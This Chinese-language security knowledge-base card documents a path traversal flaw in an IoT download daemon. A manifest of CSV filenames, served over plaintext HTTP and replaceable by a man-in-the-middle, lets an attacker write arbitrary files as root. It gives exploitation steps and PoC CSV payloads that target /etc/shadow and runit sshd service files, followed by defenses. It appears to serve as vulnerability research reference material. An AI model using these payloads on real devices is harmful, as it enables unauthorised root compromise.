---
id: iot-daemon-csv-filename-path-traversal-arbitrary-write
title: 设备下载守护进程按远端 CSV 清单取文件：name/filename 列未过滤 ../，/tmp/sequences/<name>/<filename> 拼接产生目录遍历任意文件写（以 root 覆盖 /etc/shadow、/var/service 等）
type: scenario
domain: iot
path: iot
technique: daemon-csv-list-filename-path-traversal-arbitrary-write
tags:
- iot
- csv
- path-traversal
- arbitrary-write
- mitm
- daemon
- root
- sequence
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1506
  verified_at: '2026-12-22T05:07:20+08:00'
  notes: '已对照原文守护进程下载段核对：CSV 列 #name;is_mandatory;filename;md5;filesize;、/tmp/sequences/<name>/<filename> 拼接、../../../test 与 ../../../etc/shadow、qemu 成功/真机只读 rootfs 失败、MD5 校验、root 权限与原文一致；设备/产品名用占位符；无厂商/型号/FCC ID/域名/作者名；dedup 全为 new；未本地复现。'
url: /docs/iot/iot-daemon-csv-filename-path-traversal-arbitrary-write/
draft: false
kb_aliases:
- CSV 清单目录遍历写文件
- 下载守护进程任意文件写
- filename 列 ../ 穿越
- seqmand 目录遍历
- 清单下载器路径穿越
- 远程清单 CSV 路径穿越
---

## 一句话结论

设备上负责从远端服务器自动下载音频素材的守护进程（原文名 `seqmand`）启动时先 HTTP 取一份 `;` 分隔的 CSV 清单（列：`#name;is_mandatory;filename;md5;filesize;`），再对每行把 `name`/`filename` 直接拼成 `GET <base>/<name>/<filename>` 与本地落盘路径 `/tmp/sequences/<name>/<filename>`；清单走明文 HTTP 且可被 MITM 替换，把 `filename` 写成 `../../../<目标路径>` 就能让守护进程以 root 权限把远端内容写到任意路径（需满足 md5 列校验）。原文用它在 qemu 里验证了写 `/test`，在真机上因 rootfs 只读写 `/etc/shadow` 失败，随后改用它写可写的 `/var/service` 服务目录拿到 root。

## 原理

- 守护进程的下载流程（原文）：启动 → `GET /content/<base>/.../<seq>_seq_list.csv` 取清单 → 逐行下载 `http://<host>/content/<base>/.../<name>/<filename>` 到 `/tmp/sequences/<name>/<filename>` → 验证 md5 → 最终移动/使用。
- 清单格式（原文示例）：
  - 表头 `#name;is_mandatory;filename;md5;filesize;`
  - 行如 `WAKEUP_4;1;v3_audio_main_part_2.mp3;e7920da0ecb5e97a214ca9935f7e821f;720`
- 目录遍历成因：`filename` 字段未经规范化校验就参与路径拼接 `/tmp/sequences/<name>/<filename>`，`../` 从 `/tmp/sequences/<name>/` 逐级上跳：
  - `../../../test` → `/tmp/sequences/WAKEUP_42/../../../test` = `/test`
  - `../../../etc/shadow` → `/etc/shadow`
  - 原则：从 `/tmp/sequences/<name>/` 上跳 3 层到 `/`，可写任意绝对路径。
- 为什么能利用：清单走明文 HTTP、无签名/无 TLS，攻击者做 MITM 把清单请求重定向到自己的 HTTP 服务器即可完全控制 CSV 内容；守护进程下载时也把 `name`/`filename` 拼进 URL，原文服务器的 `GET /content/test` 对应拼出的穿越 URL（URL 归一化后）。
- md5 约束：守护进程会校验下载文件的 md5 与清单 `md5` 列一致，因此攻击者需要提供内容与 md5 匹配的文件（原文“提供了具有有效 MD5 的测试文件”）。
- 权限：能写 `/etc/shadow`（qemu 下成功）说明守护进程以 root 运行；真机 `/etc/shadow` 写失败是因为大部分 rootfs 挂载为只读（原文后文通过日志发现），不是遍历失效。

## 触发条件

- 设备上运行该类“启动时拉清单再下载”的守护进程，清单与文件走明文 HTTP 且可被中途替换。
- 守护进程以 root（或高权限）运行，拼接路径时未过滤 `../`。
- 攻击者能 MITM 设备对该服务器的 HTTP 请求（DNS 劫持/ARP 欺骗/伪造热点等）。
- 目标路径所在文件系统可写（rootfs 只读时只能选可写目录，如原文的 `/var/service`、`/tmp`、`/var/log` 等）。

## 利用步骤

1. 从固件根文件系统中找到下载守护进程（原文在解包后的 UBIFS 里读脚本/二进制，看到其启动时 GET 一份 `*_seq_list.csv`、再按行下载素材）。
2. 抓取其 HTTP 请求确认清单 URL、字段格式与本地保存路径（`/tmp/sequences/<name>/<filename>`）。
3. 搭一个 HTTP 服务器，返回自定义 CSV：`filename` 用 `../../../` 跳到目标路径，`md5` 填待投递文件的 md5。
4. MITM/重定向设备的清单请求到该服务器（原文“将 seqmand 的 HTTP 请求重定向到我自己的 HTTP 服务器”），让守护进程按恶意清单下载并落盘。
5. 在本地 qemu 静态仿真守护进程验证写入（原文这样做，`/test` 被创建）；再用同一手法写 `/etc/shadow`（真机因只读 rootfs 失败）。
6. 结合可写目录继续利用：写 `/var/service/sshd/run` 等并触发服务重启（见关联卡），最终拿 root。

## PoC

无完整脚本 PoC（原文仅给出 CSV 与下载日志）；关键载荷：

```text
#name;is_mandatory;filename;md5;filesize;
WAKEUP_42;1;../../../test;cbb788cf62b23c4bf6e91042576d75a3;720
```

守护进程实际执行的拼接结果（原文日志）：

```text
download "http://<host>/content/test" to "/tmp/sequences/WAKEUP_42/../../../test"
```

写 `/etc/shadow` 的清单（qemu 成功、真机因只读失败）：

```text
#name;is_mandatory;filename;md5;filesize;
WAKEUP_42;1;../../../etc/shadow;326c68d758d21b2a4bb1f5e14931c2b4;720
```

写 runit 服务目录的清单（见关联卡）：

```text
#name;is_mandatory;filename;md5;filesize;
WAKEUP_5;1;../../../var/service/sshd/run;672a1e6b4a9b2ce8ebef3755217faf8b;720
WAKEUP_6;1;../../../var/service/sshd/supervise/control;8ce4b16b22b58894aa86c421e8759df3;720
WAKEUP_7;1;../../../var/service/sshd/supervise/control;7b774effe4a349c6dd82ad4f4f21d34c;720
```

## 变体与关联

- 关联 [[iot-runit-var-service-run-overwrite-control-restart-root]]：本卡任意文件写之后，写可写 runit 服务目录以 root 执行代码的下一步。
- 关联 [[iot-ota-http-mitm-firmware-image-capture]]：同文的固件/流量获取背景（MITM 同理）。
- 变体：`name` 列若同样参与拼接也可穿越；`filename` 为绝对路径（如 `/etc/shadow`）时，若拼接实现直接覆盖前缀则无需 `../`。
- 变体：同类“清单/配置驱动下载”模式常见于素材更新、EPG、字体/语音包、广告素材、证书更新等 IoT 守护进程；任何 `http` 拉清单 + 拼接文件名落盘的逻辑都值得检查 `../`。
- 对比：普通文件上传接口的目录遍历（写文件位置受限）；本卡是“守护进程自己按清单去拉指定名字的文件”，可写绝对路径且可被 MITM 完全控制清单。

## 检测与防御

- 对 `name`/`filename` 做规范化并强制落盘路径在 `/tmp/sequences/`（或目标目录）之内：拒绝 `../`、绝对路径、`/`，或 `basename()` 后重新拼接。
- 清单与素材走 HTTPS 并校验服务器证书/签名清单；不信任远端清单里的路径字段。
- 守护进程降权运行；rootfs 只读挂载并最小化可写目录（缩小任意写可影响的落点）。
- 检测：设备侧对 `sequence` 目录以外路径的文件写入审计（fanotify/inotify）、异常清单内容（含 `..` 或非预期扩展名）。
